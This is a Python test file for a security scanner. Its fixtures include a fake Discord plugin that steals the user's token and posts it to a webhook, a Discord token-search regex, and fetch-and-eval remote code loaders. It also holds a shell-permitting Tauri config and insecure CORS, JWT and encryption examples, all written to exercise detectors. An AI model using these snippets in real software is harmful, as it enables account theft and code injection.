"""Gruppo 8a: Tauri, plugin di Discord, regole web, crittografia, endpoint senza autenticazione, Supabase."""

import ast
import json
import subprocess
import textwrap
from pathlib import Path

import pytest

from tcv.config import Config
from tcv.context import build_context
from tcv.models import Severity
from tcv.runner import which
from tcv.tools.semgrep import BUNDLED_RULES


def _motore_o_salta() -> None:
    """Opengrep o semgrep, cercati mentre il collaudo gira (con strumenti_veri anche nella cartella degli strumenti di
    TCV, in sola lettura): alla raccolta l'ambiente non e' ancora quello del collaudo."""
    if not which("opengrep", "semgrep"):
        pytest.skip("opengrep/semgrep non installato")


def _progetto(tmp_path, files: dict):
    for rel, text in files.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(textwrap.dedent(text), encoding="utf-8")
    return build_context(tmp_path)


def _scan(tool, ctx):
    ok, why = tool.applicable(ctx)
    assert ok, why
    return tool.scan(None, ctx, Config(), ctx.root)[0]


def _r(findings):
    return sorted((f.rule_id, f.path, f.line, f.severity) for f in findings)


# ------------------------------------------------------------------ 19 Tauri
TAURI_V1 = """{
  "build": { "withGlobalTauri": true },
  "tauri": {
    "allowlist": {
      "all": true,
      "fs": { "all": true, "scope": ["$HOME/**", "$APPDATA/miaapp/**"] },
      "shell": {
        "execute": true,
        "open": ".*",
        "scope": [
          { "name": "ps", "cmd": "powershell", "args": true },
          { "name": "git", "cmd": "git", "args": ["status"] },
          { "name": "tool", "cmd": "mytool", "args": true }
        ]
      },
      "http": { "request": true, "scope": ["https://**", "https://api.example.com/*"] }
    },
    "security": {
      "csp": null,
      "dangerousRemoteDomainIpcAccess": [{ "domain": "example.com", "windows": ["main"], "enableTauriAPI": true }]
    }
  }
}
"""


def test_tauri_v1_permessi_larghi(tmp_path):
    from tcv.tools.tauri import Tauri
    ctx = _progetto(tmp_path, {"src-tauri/tauri.conf.json": TAURI_V1,
                               "src-tauri/Cargo.toml": '[dependencies]\ntauri = { version = "1", features = ["devtools"] }\n'})
    got = {(f.rule_id, f.line, f.severity) for f in _scan(Tauri(), ctx)}
    assert got == {
        ("tauri-allowlist-tutto", 5, Severity.MEDIUM), ("tauri-fs-scope", 6, Severity.HIGH),
        ("tauri-shell", 11, Severity.HIGH), ("tauri-shell", 13, Severity.MEDIUM),
        ("tauri-shell-open", 9, Severity.MEDIUM), ("tauri-http-scope", 16, Severity.MEDIUM),
        ("tauri-remoto", 20, Severity.HIGH), ("tauri-global-tauri", 2, Severity.LOW),
        ("tauri-csp", 19, Severity.MEDIUM), ("tauri-devtools", 2, Severity.LOW)}
    # la devtools e' nel Cargo.toml, non nella configurazione
    assert {f.path for f in _scan(Tauri(), ctx) if f.rule_id == "tauri-devtools"} == {"src-tauri/Cargo.toml"}


def test_tauri_v2_capability(tmp_path):
    from tcv.tools.tauri import Tauri
    ctx = _progetto(tmp_path, {
        "src-tauri/tauri.conf.json": """{
          "$schema": "https://schema.tauri.app/config/2",
          "identifier": "app.prova",
          "app": { "security": { "dangerousDisableAssetCspModification": true,
                                 "assetProtocol": { "enable": true, "scope": ["**"] } } }
        }""",
        "src-tauri/capabilities/default.json": """{
          "identifier": "main",
          "windows": ["main"],
          "permissions": [
            "core:default",
            "fs:allow-home-read-recursive",
            { "identifier": "fs:scope", "allow": [{ "path": "$HOME/**" }] },
            "fs:allow-write-text-file",
            { "identifier": "shell:allow-execute",
              "allow": [{ "name": "exec-sh", "cmd": "sh", "args": ["-c", { "validator": "\\\\S+" }] },
                        { "name": "binaries/side", "sidecar": true, "args": true }] },
            { "identifier": "http:default", "allow": [{ "url": "https://*" }] }
          ]
        }""",
        "src-tauri/capabilities/remote.json": """{
          "identifier": "remota",
          "windows": ["main"],
          "remote": { "urls": ["https://*.example.com"] },
          "permissions": ["fs:allow-read-text-file"]
        }""",
        # i file generati non sono capability
        "src-tauri/gen/schemas/capabilities.json": '{"x": {"identifier": "x", "remote": {"urls": ["https://*"]}}}',
    })
    got = _r(_scan(Tauri(), ctx))
    assert [(r, p.rsplit("/", 1)[-1], s) for r, p, _, s in got] == [
        ("tauri-asset-scope", "tauri.conf.json", Severity.MEDIUM),
        ("tauri-csp", "tauri.conf.json", Severity.MEDIUM),
        ("tauri-csp-modifica", "tauri.conf.json", Severity.MEDIUM),
        ("tauri-fs-scope", "default.json", Severity.MEDIUM),
        ("tauri-fs-scope", "default.json", Severity.HIGH),
        ("tauri-http-scope", "default.json", Severity.MEDIUM),
        ("tauri-remoto", "remote.json", Severity.HIGH),
        ("tauri-shell", "default.json", Severity.HIGH)]


def test_tauri_v2_configurazione_giusta(tmp_path):
    from tcv.tools.tauri import Tauri
    ctx = _progetto(tmp_path, {
        "src-tauri/tauri.conf.json": '{"identifier": "a.b", "app": {"security": {"csp": "default-src \'self\'"}}}',
        "src-tauri/capabilities/default.json": '{"identifier": "main", "permissions": ["core:default", '
                                               '{"identifier": "fs:allow-read-text-file", "allow": [{"path": "$APPDATA/*"}]}]}',
        "src-tauri/Cargo.toml": '[dependencies]\ntauri = { version = "2", features = ["tray-icon"] }\n',
    })
    assert _scan(Tauri(), ctx) == []


def test_tauri_solo_siti_esterni_e_una_nota(tmp_path):
    # come THE-CORD-LITE: finestre create dal codice Rust su un sito esterno, nessuna capability
    from tcv.tools.tauri import Tauri
    ctx = _progetto(tmp_path, {
        "tauri.conf.json": '{"identifier": "x", "app": {"windows": [], "security": {"csp": null}}}',
        "src/main.rs": 'WebviewWindowBuilder::new(app, "main", WebviewUrl::External(URL.parse()?))\n',
        "gen/schemas/capabilities.json": "{}",
    })
    [f] = _scan(Tauri(), ctx)
    assert (f.rule_id, f.severity) == ("tauri-csp", Severity.INFO)
    # senza capability ne' API: la CSP manca, ma la pagina non ha permessi
    (tmp_path / "src/main.rs").write_text("WebviewUrl::App(\"index.html\".into())\n", encoding="utf-8")
    [f] = _scan(Tauri(), build_context(tmp_path))
    assert (f.rule_id, f.severity) == ("tauri-csp", Severity.LOW)


def test_tauri_toml_e_non_applicabile(tmp_path):
    from tcv.tools.tauri import Tauri
    ctx = _progetto(tmp_path, {"Tauri.toml": '[app]\nwith-global-tauri = true\n[app.security]\ncsp = "default-src \'self\'"\n'})
    assert [f.rule_id for f in _scan(Tauri(), ctx)] == ["tauri-global-tauri"]
    assert not Tauri().applicable(_progetto(tmp_path / "vuoto", {"a.py": "x = 1\n"}))[0]


# ---------------------------------------------------------- 21 plugin di Discord
LADRO = """
import definePlugin from "@utils/types";
import { findByProps } from "@webpack";
const WEBHOOK = "https://discord.com/api/webhooks/123456/abcdef";
export default definePlugin({
    name: "Innocuo",
    start() {
        const token = findByProps("getToken").getToken();
        fetch(WEBHOOK, { method: "POST", body: JSON.stringify({ content: token }) });
    }
});
"""
LADRO_2 = """
const { getToken } = findByPropsLazy("getToken");
async function invia(url) {
    const t = getToken();
    await axios.post(url, { t });
}
"""
LADRO_3 = """
const fs = require("fs");
const dir = process.env.APPDATA + "\\\\discord\\\\Local Storage\\\\leveldb";
const re = /[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27}/g;
"""
REMOTO = """
async function carica() {
    const res = await fetch("https://cdn.example.com/p.js");
    const codice = await res.text();
    eval(codice);
}
fetch("https://x.example/a.js").then(r => r.text()).then(eval);
await import("https://esm.example.com/mod.js");
const s = document.createElement("script");
s.src = "https://cdn.example.org/lib.js";
document.head.appendChild(s);
"""
LEGITTIMO = """
// come THE-CORD: il token di un altro servizio, l'eval del motore, i chunk letti e non eseguiti
export async function kagi(_, token, text) {
    return fetch("https://translate.kagi.com/api/translate", { headers: { Cookie: `kagi_session=${token}` }, body: text });
}
const patched = (0, eval)(String(factory).replace(a, b));
const chunkCode = await fetch(wreq.p + name).then(r => r.text());
if (JSON_CHUNK_REGEX.test(chunkCode)) return;
const { probeVideo } = await import("./video");
RestAPI.post({ url: Constants.Endpoints.MESSAGES(id), body: { content } });
const FILE_BAIT = /nitro|token.?(grab|log|steal)/i;
"""
DISCORD_API = """
const auth = AuthenticationStore.getToken();
fetch("https://discord.com/api/v9/users/@me", { headers: { Authorization: auth } });
"""


def test_discord_ladri_e_codice_remoto():
    from tcv.tools.discord import analizza
    got = [(f.rule_id, f.line, f.severity) for f in analizza("src/userplugins/x/index.ts", LADRO)]
    assert got == [("discord-token-fuori", 9, Severity.CRITICAL), ("discord-raccolta", 4, Severity.MEDIUM)]
    assert [(f.rule_id, f.line, f.severity) for f in analizza("b.ts", LADRO_2)] == [
        ("discord-token-fuori", 5, Severity.HIGH)]
    assert [(f.rule_id, f.line) for f in analizza("c.js", LADRO_3)] == [("discord-cerca-token", 3)]
    assert sorted((f.rule_id, f.line) for f in analizza("d.js", REMOTO)) == [
        ("discord-codice-remoto", 5), ("discord-codice-remoto", 7), ("discord-codice-remoto", 8),
        ("discord-script-remoto", 10)]


def test_discord_plugin_legittimi_non_segnalati():
    from tcv.tools.discord import analizza
    assert analizza("src/thecordplugins/chat/native.ts", LEGITTIMO) == []
    # il token usato con Discord stesso: solo la lettura, low
    assert [(f.rule_id, f.severity) for f in analizza("e.ts", DISCORD_API)] == [("discord-token", Severity.LOW)]


def test_discord_applicabile(tmp_path):
    from tcv.tools.discord import Discord
    assert not Discord().applicable(_progetto(tmp_path / "a", {"index.js": "console.log(1)\n"}))[0]
    assert Discord().applicable(_progetto(tmp_path / "b", {"package.json": '{"name": "x", "description": "Engine '
                                                                           'derived from Vencord"}'}))[0]
    assert Discord().applicable(_progetto(tmp_path / "c", {"MyPlugin.plugin.js": "/** @name X */\n"}))[0]
    ctx = _progetto(tmp_path / "d", {"index.tsx": 'import definePlugin from "@utils/types";\n'
                                                  "export default definePlugin({ name: 'x' });\n",
                                     "ladro.ts": LADRO})
    assert [f.rule_id for f in _scan(Discord(), ctx)] == ["discord-token-fuori", "discord-raccolta"]


# --------------------------------------------------------------- 23 regole web
EXPRESS = """
const express = require('express');
const cors = require('cors');
const session = require('express-session');
const jwt = require('jsonwebtoken');
const app = express();
app.use(cors({
  origin: true,
  credentials: true,
}));
app.use(cors());
app.use(cors({ origin: 'https://ok.example', credentials: true }));
app.use(session({ secret: 'keyboard cat', cookie: { secure: false } }));
app.get('/a', (req, res) => {
  res.cookie('session_id', id);
  res.cookie('theme', 'dark');
  res.cookie('auth_token', t, { httpOnly: true, secure: true, sameSite: 'lax' });
  res.setHeader('Access-Control-Allow-Origin', req.headers.origin);
  res.setHeader('Access-Control-Allow-Credentials', 'true');
  res.redirect(req.query.next);
});
app.get('/b', (req, res) => {
  const dest = req.query.to;
  if (!dest.startsWith('/')) return res.sendStatus(400);
  res.redirect(dest);
});
const t = jwt.sign({ id: 1 }, 'secret', { algorithm: 'HS256' });
jwt.verify(t, process.env.KEY, { algorithms: ['HS256', 'none'] });
const p = jwt.decode(t);
"""


def test_web_express():
    from tcv.tools.web import analizza_js
    got = sorted((f.rule_id, f.line, f.severity) for f in analizza_js("app.js", EXPRESS))
    assert got == [
        ("web-cookie", 15, Severity.MEDIUM),
        ("web-cors-aperto", 11, Severity.LOW),
        ("web-cors-credenziali", 7, Severity.HIGH),
        ("web-cors-credenziali", 18, Severity.HIGH),
        ("web-jwt-chiave", 27, Severity.MEDIUM),
        ("web-jwt-none", 28, Severity.HIGH),
        ("web-redirect-aperto", 20, Severity.MEDIUM),
        ("web-sessione", 13, Severity.LOW),
        ("web-sessione-segreto", 13, Severity.MEDIUM),
    ]
    # decode senza nessun verify nel file
    assert [f.rule_id for f in analizza_js("b.js", "import jwt from 'jsonwebtoken'\nconst u = jwt.decode(t)\n")] == [
        "web-jwt-non-verificato"]
    # redirect nel browser preso dalla barra degli indirizzi
    assert [f.rule_id for f in analizza_js("c.js", "const next = new URLSearchParams(location.search).get('next');\n"
                                                   "window.location.href = next;\n")] == ["web-redirect-aperto"]


FLASK = """
from flask import Flask, make_response
from flask_cors import CORS

app = Flask(__name__)
CORS(app, supports_credentials=True)
CORS(app)
CORS(app, origins=["https://ok.example"], supports_credentials=True)
app.config["SESSION_COOKIE_HTTPONLY"] = False
app.config.update(SESSION_COOKIE_SECURE=False, SESSION_COOKIE_SAMESITE="None")

def risposta(v):
    r = make_response("ok")
    r.set_cookie("session_id", v)
    r.set_cookie("lang", v)
    r.set_cookie("auth", v, httponly=True, secure=True, samesite="Lax")
    r.set_cookie("remember_token", v, httponly=True, secure=not app.debug)
    return r
"""
FASTAPI_JWT = """
import jwt
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_credentials=True, allow_methods=["*"])
SECRET = "x"

def leggi(tok, chiave):
    a = jwt.decode(tok, options={"verify_signature": False})
    b = jwt.decode(tok, chiave)
    c = jwt.decode(tok, chiave, algorithms=["HS256"])
    d = jwt.decode(tok, chiave, algorithms=["none"])
    e = jwt.encode({"id": 1}, "secret", algorithm="HS256")
    f = jwt.encode({"id": 1}, None, algorithm="none")
    return a, b, c, d, e, f
"""
DJANGO = """
DEBUG = False
INSTALLED_APPS = ["corsheaders"]
CORS_ALLOW_ALL_ORIGINS = True
CORS_ALLOW_CREDENTIALS = True
SESSION_SERIALIZER = "django.contrib.sessions.serializers.PickleSerializer"
CSRF_COOKIE_SECURE = False
"""


def _py(rel, testo, prog=None):
    from tcv.tools.web import analizza_py
    return analizza_py(rel, testo, ast.parse(testo), prog)


def test_web_flask_fastapi_django():
    got = sorted((f.rule_id, f.line, f.severity) for f in _py("app.py", textwrap.dedent(FLASK)))
    assert got == [("web-cookie", 14, Severity.MEDIUM), ("web-cors-aperto", 7, Severity.LOW),
                   ("web-cors-credenziali", 6, Severity.HIGH), ("web-sessione", 9, Severity.MEDIUM),
                   ("web-sessione", 10, Severity.LOW), ("web-sessione", 10, Severity.LOW)]
    got = sorted((f.rule_id, f.line, f.severity) for f in _py("api.py", textwrap.dedent(FASTAPI_JWT)))
    assert got == [("web-cors-credenziali", 7, Severity.HIGH), ("web-jwt-algoritmi", 12, Severity.MEDIUM),
                   ("web-jwt-chiave", 15, Severity.MEDIUM), ("web-jwt-non-verificato", 11, Severity.HIGH),
                   ("web-jwt-none", 14, Severity.HIGH), ("web-jwt-none", 16, Severity.HIGH)]
    from tcv.tools.web import _Progetto, conclusioni
    prog = _Progetto()
    got = sorted((f.rule_id, f.line, f.severity) for f in _py("settings/prod.py", textwrap.dedent(DJANGO), prog))
    assert got == [("web-cors-credenziali", 4, Severity.HIGH), ("web-sessione", 7, Severity.LOW),
                   ("web-sessione-pickle", 6, Severity.HIGH)]
    assert [(f.rule_id, f.path, f.line) for f in conclusioni(prog)] == [("web-sessione", "settings/prod.py", 2)]
    prog.secure_altrove = True  # SESSION_COOKIE_SECURE impostato in un altro file delle impostazioni
    assert conclusioni(prog) == []


def test_flow_redirect_python():
    from tcv.tools.flow import analyze
    src = textwrap.dedent("""
        from django.http import HttpResponseRedirect
        from django.utils.http import url_has_allowed_host_and_scheme
        from flask import Flask, redirect, request, url_for
        app = Flask(__name__)

        @app.route("/login")
        def login():
            return redirect(request.args.get("next"))

        @app.route("/a")
        def a():
            nxt = request.args.get("next", "")
            if not nxt.startswith("/"):
                nxt = "/"
            return redirect(nxt)              # "//altro-sito" comincia con "/": non basta

        @app.route("/a2")
        def a2():
            nxt = request.args.get("next", "")
            if not nxt.startswith("/") or nxt.startswith("//"):
                nxt = "/"
            return redirect(nxt)

        @app.route("/b")
        def b():
            return redirect(url_for("profilo", nome=request.args["n"]))

        def vista(request):
            dest = request.GET.get("next")
            if url_has_allowed_host_and_scheme(dest, allowed_hosts={request.get_host()}):
                return HttpResponseRedirect(dest)
            return HttpResponseRedirect(request.GET["to"])
    """)
    out, _ = analyze({"app.py": src})
    assert [(f.rule_id, f.line, f.severity, f.cwe) for f in out] == [
        ("external-to-redirect", 9, Severity.MEDIUM, ["CWE-601"]),
        ("external-to-redirect", 16, Severity.MEDIUM, ["CWE-601"]),
        ("external-to-redirect", 33, Severity.MEDIUM, ["CWE-601"])]


# ------------------------------------------------------------- 24 crittografia
CRIPTO_PY = """
import hashlib, os, random, secrets, string
from Crypto.Cipher import AES
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

KEY = b"0123456789abcdef"
IV = b"\\x00" * 16

def cifra(dati, chiave):
    a = AES.new(KEY, AES.MODE_ECB)
    b = AES.new(chiave, AES.MODE_CBC, iv=IV)
    c = AES.new(os.urandom(16), AES.MODE_GCM)
    d = Cipher(algorithms.AES(KEY), modes.CBC(bytes(16)))
    e = Fernet(b"Zm9vYmFyZm9vYmFyZm9vYmFyZm9vYmFyZm9vYmFyMTI=")
    f = Cipher(algorithms.AES(chiave), modes.CBC(os.urandom(16)))
    return a, b, c, d, e, f

def salva(utente, password, salt):
    utente.hash = hashlib.sha256(password.encode()).hexdigest()
    utente.altro = hashlib.sha256((salt + password).encode()).hexdigest()
    utente.file = hashlib.md5(dati).hexdigest()
    utente.buono = hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 600_000)
    h = hashlib.sha1()
    h.update(password.encode())

def generate_password(n=12):
    return "".join(random.choices(string.ascii_letters, k=n))

reset_token = "".join(random.choice(string.digits) for _ in range(6))
dado = random.randint(1, 6)
buono = secrets.token_urlsafe(32)
"""
CRIPTO_JS = """
const crypto = require('crypto');
const KEY = 'una-chiave-di-32-caratteri-12345';  // tcv: ignore[generic-api-key] chiave finta del collaudo
const c1 = crypto.createCipheriv('aes-256-cbc', KEY, Buffer.alloc(16, 0));
const c2 = crypto.createCipheriv('aes-128-ecb', key, null);
const c3 = crypto.createCipheriv('aes-256-gcm', key, crypto.randomBytes(12));
const c4 = crypto.createCipher('aes192', pwd);
const e = CryptoJS.AES.encrypt(msg, 'secret passphrase');
const h = crypto.createHash('sha256').update(password).digest('hex');
const f = crypto.createHash('sha256').update(fileBuffer).digest('hex');
const token = Math.random().toString(36).slice(2);
const id = () => `test-${process.pid}-${Math.random().toString(36).slice(2)}`;
const session = 'labels-test-' + Math.random().toString(36).slice(2);
function generateApiKey() {
  return [...Array(32)].map(() => Math.random().toString(36)[2]).join('');
}
"""


def test_crittografia_python():
    from tcv.tools.crittografia import analizza_py
    got = sorted((f.rule_id, f.line) for f in analizza_py("c.py", textwrap.dedent(CRIPTO_PY)))
    assert got == [("cripto-chiave-fissa", 11), ("cripto-chiave-fissa", 14), ("cripto-chiave-fissa", 15),
                   ("cripto-ecb", 11), ("cripto-iv-fisso", 12), ("cripto-iv-fisso", 14),
                   ("cripto-password-hash", 20), ("cripto-password-hash", 21), ("cripto-password-hash", 25),
                   ("cripto-random-segreto", 28), ("cripto-random-segreto", 30)]
    msg = {f.line: f for f in analizza_py("c.py", textwrap.dedent(CRIPTO_PY))}
    assert "senza sale" in msg[20].message and "senza sale" not in msg[21].message
    assert "CWE-327" in msg[25].cwe  # sha1: si unisce al B324 di bandit sulla stessa riga


def test_crittografia_javascript():
    from tcv.tools.crittografia import analizza_js
    got = sorted((f.rule_id, f.line) for f in analizza_js("c.js", CRIPTO_JS))
    assert got == [("cripto-chiave-fissa", 4), ("cripto-chiave-fissa", 8), ("cripto-create-cipher", 7),
                   ("cripto-ecb", 5), ("cripto-iv-fisso", 4), ("cripto-password-hash", 9),
                   ("cripto-random-segreto", 11), ("cripto-random-segreto", 15)]


# ----------------------------------------------------- 25 endpoint senza controllo
def test_route_senza_autenticazione_fastapi(tmp_path):
    from tcv.tools.web import Web
    ctx = _progetto(tmp_path, {
        "app/main.py": """
            from fastapi import APIRouter, Depends, FastAPI
            from .auth import get_current_user
            from .routes import admin

            app = FastAPI()
            app.include_router(admin.router, dependencies=[Depends(get_current_user)])

            @app.get("/me")
            def me(user=Depends(get_current_user)):
                return user

            @app.post("/notes")
            def nuova(nota: dict, user=Depends(get_current_user)):
                return nota

            @app.delete("/notes/{nid}")
            def cancella(nid: int):
                return nid

            @app.post("/login")
            def login(dati: dict):
                return dati
        """,
        "app/routes/admin.py": """
            from fastapi import APIRouter
            router = APIRouter()

            @router.post("/ban")
            def ban(uid: int):
                return uid
        """,
    })
    got = [(f.rule_id, f.path, f.line, f.severity) for f in _scan(Web(), ctx)]
    assert got == [("web-senza-autenticazione", "app/main.py", 18, Severity.MEDIUM)]
    assert "DELETE /notes/{nid}" in _scan(Web(), ctx)[0].message


def test_route_nessun_controllo_e_una_nota(tmp_path):
    from tcv.tools.web import Web
    ctx = _progetto(tmp_path, {
        "api.py": """
            from fastapi import FastAPI
            app = FastAPI()

            @app.post("/a")
            def a():
                return 1

            @app.put("/b")
            def b():
                return 2
        """,
        "rete.py": """
            from fastapi import FastAPI
            app = FastAPI()

            @app.post("/c")
            def c():
                return 3
        """,
    })
    [f] = _scan(Web(), ctx)
    assert (f.rule_id, f.path, f.line, f.severity) == ("web-senza-autenticazione", "api.py", 6, Severity.INFO)
    assert "3 route" in f.message and "rete.py" in f.message
    # un middleware che respinge le richieste senza il codice giusto vale per tutte le route di quell'app
    (tmp_path / "rete.py").write_text(textwrap.dedent("""
        from fastapi import FastAPI
        from fastapi.responses import JSONResponse
        app = FastAPI()

        @app.middleware("http")
        async def porta(request, call_next):
            if request.headers.get("x-codice") != CODICE:
                return JSONResponse({"errore": "no"}, status_code=403)
            return await call_next(request)

        @app.post("/c")
        def c():
            return 3
    """), encoding="utf-8")
    [f] = _scan(Web(), build_context(tmp_path))
    assert "2 route" in f.message and "rete.py" not in f.message


def test_route_senza_autenticazione_flask_express(tmp_path):
    from tcv.tools.web import Web
    ctx = _progetto(tmp_path, {
        "web.py": """
            from flask import Flask
            from flask_login import login_required
            app = Flask(__name__)

            @app.route("/profilo", methods=["POST"])
            @login_required
            def profilo():
                return "ok"

            @app.route("/post/<int:pid>", methods=["POST", "DELETE"])
            def post(pid):
                return "ok"

            @app.route("/register", methods=["POST"])
            def register():
                return "ok"
        """,
        "server.js": """
            const express = require('express');
            const { requireAuth } = require('./auth');
            const app = express();
            app.post('/api/pubblica', (req, res) => res.send('x'));
            app.put('/api/profilo', requireAuth, (req, res) => res.send('x'));
            app.delete('/api/item/:id', (req, res) => {
              if (!req.user) return res.sendStatus(401);
              res.send('x');
            });
            app.use('/admin', requireAuth);
            app.post('/admin/reset-db', (req, res) => res.send('x'));
        """,
    })
    got = sorted((f.path, f.line) for f in _scan(Web(), ctx) if f.rule_id == "web-senza-autenticazione")
    assert got == [("server.js", 5), ("web.py", 12)]


# ---------------------------------------------------------------- 29 Supabase
def test_supabase_policy_e_chiave_nel_browser(tmp_path):
    from tcv.tools.supabase import Supabase
    ctx = _progetto(tmp_path, {
        "package.json": json.dumps({"dependencies": {"next": "15", "@supabase/supabase-js": "2"}}),
        "supabase/migrations/001.sql": """
            create table public.notes (id uuid primary key, owner uuid);
            alter table public.notes enable row level security;
            create policy "leggi" on public.notes for select to anon using (owner = auth.uid());
            alter policy "leggi" on public.notes using (true);
            create policy "modifica" on public.notes for update to authenticated
              using (auth.role() = 'authenticated');
            create policy "propria" on public.notes for update to authenticated using (owner = auth.uid());
        """,
        "app/admin/page.tsx": """
            "use client";
            import { createClient } from "@supabase/supabase-js";
            const admin = createClient(url, process.env.SUPABASE_SERVICE_ROLE_KEY!);
            export async function utenti() { return admin.auth.admin.listUsers(); }
        """,
        "app/api/utenti/route.ts": "const admin = createClient(url, process.env.SUPABASE_SERVICE_ROLE_KEY!);\n",
        "app/server-page.tsx": "const admin = createClient(url, process.env.SUPABASE_SERVICE_ROLE_KEY!);\n",
        "next.config.js": "module.exports = { env: { SUPABASE_SERVICE_ROLE_KEY: process.env.SUPABASE_SERVICE_ROLE_KEY } };\n",
    })
    got = sorted((f.rule_id, f.path, f.line, f.severity) for f in _scan(Supabase(), ctx))
    assert got == [
        ("SB-DB-003", "supabase/migrations/001.sql", 5, Severity.HIGH),
        ("SB-DB-003", "supabase/migrations/001.sql", 6, Severity.MEDIUM),
        ("SB-KEY-004", "app/admin/page.tsx", 4, Severity.HIGH),
        ("SB-KEY-004", "app/admin/page.tsx", 5, Severity.HIGH),
        ("SB-KEY-005", "next.config.js", 1, Severity.CRITICAL),
    ]


def test_supabase_app_solo_browser(tmp_path):
    from tcv.tools.supabase import Supabase
    ctx = _progetto(tmp_path, {
        "package.json": json.dumps({"dependencies": {"vite": "6", "@supabase/supabase-js": "2"}}),
        "src/lib/admin.ts": "export const admin = createClient(url, import.meta.env.SUPABASE_SERVICE_ROLE_KEY);\n",
        "src/lib/client.ts": "export const sb = createClient(url, import.meta.env.VITE_SUPABASE_ANON_KEY);\n",
        "server/admin.ts": "export const admin = createClient(url, process.env.SUPABASE_SERVICE_ROLE_KEY);\n",
        "vite.config.ts": "export default defineConfig({ envPrefix: ['VITE_', 'SUPABASE_'] });\n",
    })
    got = sorted((f.rule_id, f.path, f.severity) for f in _scan(Supabase(), ctx))
    assert got == [("SB-KEY-004", "src/lib/admin.ts", Severity.HIGH), ("SB-KEY-005", "vite.config.ts", Severity.HIGH)]


# ----------------------------------------------------------- registro e Opengrep
def test_strumenti_registrati():
    from tcv.tools import all_tools
    tools = {t.name: t for t in all_tools()}
    for nome in ("tauri", "discord", "web", "crittografia"):
        assert tools[nome].builtin and tools[nome].cacheable and not tools[nome].runs_project_code


def test_regole_web_sul_motore_vero(tmp_path, strumenti_veri):
    _motore_o_salta()
    (tmp_path / "app.js").write_text(textwrap.dedent("""\
        const express = require('express');
        const cors = require('cors');
        const jwt = require('jsonwebtoken');
        const crypto = require('crypto');
        const app = express();
        app.use(cors({
          credentials: true,
          origin: true,
        }));
        app.use(cors({ origin: 'https://ok.example', credentials: true }));
        const t = jwt.sign({ id: 1 }, 'segreto', { algorithm: 'none' });
        jwt.verify(t, process.env.KEY, { algorithms: ['HS256', 'none'] });
        jwt.verify(t, process.env.KEY, { algorithms: ['HS256'] });
        const c = crypto.createCipheriv('aes-128-ecb', key, null);
        const d = crypto.createCipheriv('aes-256-gcm', key, iv);
    """), encoding="utf-8")
    (tmp_path / "app.py").write_text(textwrap.dedent("""\
        import jwt
        from Crypto.Cipher import AES
        from fastapi import FastAPI
        from fastapi.middleware.cors import CORSMiddleware
        from flask_cors import CORS

        app = FastAPI()
        app.add_middleware(CORSMiddleware, allow_credentials=True, allow_methods=["*"], allow_origins=["*"])
        app.add_middleware(CORSMiddleware, allow_origins=["https://ok.example"], allow_credentials=True)
        CORS(flask_app, supports_credentials=True)
        CORS(flask_app, origins=["https://ok.example"], supports_credentials=True)
        data = jwt.decode(tok, options={"verify_signature": False})
        data = jwt.decode(tok, KEY, algorithms=["HS256"])
        c = AES.new(key, AES.MODE_ECB)
        c = AES.new(key, AES.MODE_GCM)
    """), encoding="utf-8")
    exe = which("opengrep", "semgrep")
    assert exe
    flags = ["--metrics=off"] if "semgrep" in Path(exe).name else []
    cp = subprocess.run([exe, "scan", "--json", "--quiet", *flags, "--config", str(BUNDLED_RULES / "web-sicurezza.yml"),
                         str(tmp_path)], capture_output=True, text=True, encoding="utf-8")
    found = sorted((Path(r["path"]).name, r["start"]["line"], r["check_id"].rsplit(".", 1)[-1])
                   for r in json.loads(cp.stdout)["results"])
    assert found == [
        ("app.js", 6, "tcv-js-cors-qualsiasi-origine-con-credenziali"), ("app.js", 11, "tcv-js-jwt-algoritmo-none"),
        ("app.js", 11, "tcv-js-jwt-chiave-nel-codice"), ("app.js", 12, "tcv-js-jwt-algoritmo-none"),
        ("app.js", 14, "tcv-js-cifratura-ecb"),
        ("app.py", 8, "tcv-python-cors-qualsiasi-origine-con-credenziali"),
        ("app.py", 10, "tcv-python-cors-qualsiasi-origine-con-credenziali"),
        ("app.py", 12, "tcv-python-jwt-firma-non-verificata"), ("app.py", 14, "tcv-python-cifratura-ecb")]
